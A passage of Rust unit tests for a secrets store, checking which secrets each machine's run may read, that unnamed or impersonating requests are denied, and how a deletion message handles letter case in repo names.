    fn a_run_reads_for_each_machine_only_the_names_that_its_settings_have() {
        let world = World::new("run-settings");
        let store = Secrets::open(&world.root(), Box::new(world.keyring.clone())).unwrap();
        store.put(LOCAL_STORE, &Scope::Org, "STORED", "stored value").unwrap();
        let machines = ["one".to_string(), "two".to_string(), "lost".to_string()];
        let rule = settings(&[(HERE, &["DEPLOY"])]);
        let from = [("DEPLOY".to_string(), LOCAL_STORE.to_string(), "STORED".to_string())];
        let here = world.ask_by(true, &rule, |s| s.for_run_from(&token(), &from, &[])).unwrap().remove(0).unwrap();
        // GH_TOKEN is not named. DEPLOY is, but not the name it has in its store
        assert_eq!(here.values, Values::new());
        assert_eq!(here.denied.keys().collect::<Vec<_>>(), ["DEPLOY", "GH_TOKEN"]);
        let both = settings(&[(HERE, &["DEPLOY", "STORED"])]);
        let here = world.ask_by(true, &both, |s| s.for_run_from(&token(), &from, &[])).unwrap().remove(0).unwrap();
        assert_eq!(here.values.keys().collect::<Vec<_>>(), ["DEPLOY"]);
        assert_eq!(here.denied.keys().collect::<Vec<_>>(), ["GH_TOKEN"]);
        let all = world.ask_by(true, &both, |s| s.for_run(&token(), &machines)).unwrap();
        assert!(all[3].is_err(), "a machine whose settings cannot be read gets nothing");
    }

    #[test]
    fn a_run_over_machines_has_the_secrets_of_each_and_the_reason_of_the_one_without() {
        for has_keyring in [true, false] {
            let world = World::new("run").with_azworkspace();
            let machines = ["bad".to_string(), "good".to_string(), HERE.to_string()];
            let got = world.ask(has_keyring, |s| s.for_run(&token(), &machines)).unwrap();
            let own = if has_keyring { VALUE } else { "from the list" };
            assert_eq!(got[0].as_ref().unwrap().values["GH_TOKEN"].as_str(), own, "this machine");
            assert!(got[1].as_ref().is_err_and(|why| is_named(why)), "window {has_keyring}: {:?}", got[1]);
            assert_eq!(got[2].as_ref().unwrap().values["GH_TOKEN"].as_str(), "from the list");
            assert!(got[3].is_err(), "another machine under the name of this one");
            assert_eq!(world.opened.get(), usize::from(has_keyring), "the own keyring is for the jobs on this machine");
        }
    }

    #[test]
    fn a_machine_under_the_name_of_this_one_gets_nothing() {
        let world = World::new("local").with_azworkspace();
        assert!(world.ask(true, |s| s.for_machine(&token(), HERE)).is_err());
        assert!(world.ask(false, |s| s.for_machine(&token(), HERE)).is_err());
        assert!(!world.home.join("asked").exists() && world.opened.get() == 0);
    }
}

#[test]
fn a_deletion_names_the_value_in_small_letters_only_when_there_is_one() {
    let (typed, known) = (Scope::Repo("Alice/Shop".to_string()), Scope::Repo("alice/shop".to_string()));
    let there = |scope: &Scope, versions: u64| azlin_secrets::Versions {
        scope: scope.clone(),
        all: (1..=versions).map(|version| azlin_secrets::VersionInfo { version, created_at: 1 }).collect(),
    };
    let why = other_letters("TOKEN", &typed, &there(&known, 1)).unwrap();
    assert!(why.starts_with("nothing was deleted") && why.contains("--repo alice/shop"), "{why}");
    assert_eq!(other_letters("TOKEN", &typed, &there(&known, 0)), None, "there is no value in small letters either");
    assert_eq!(other_letters("TOKEN", &typed, &there(&typed, 1)), None, "the old entry is the one that was named");
    assert_eq!(other_letters("TOKEN", &known, &there(&known, 1)), None);
}
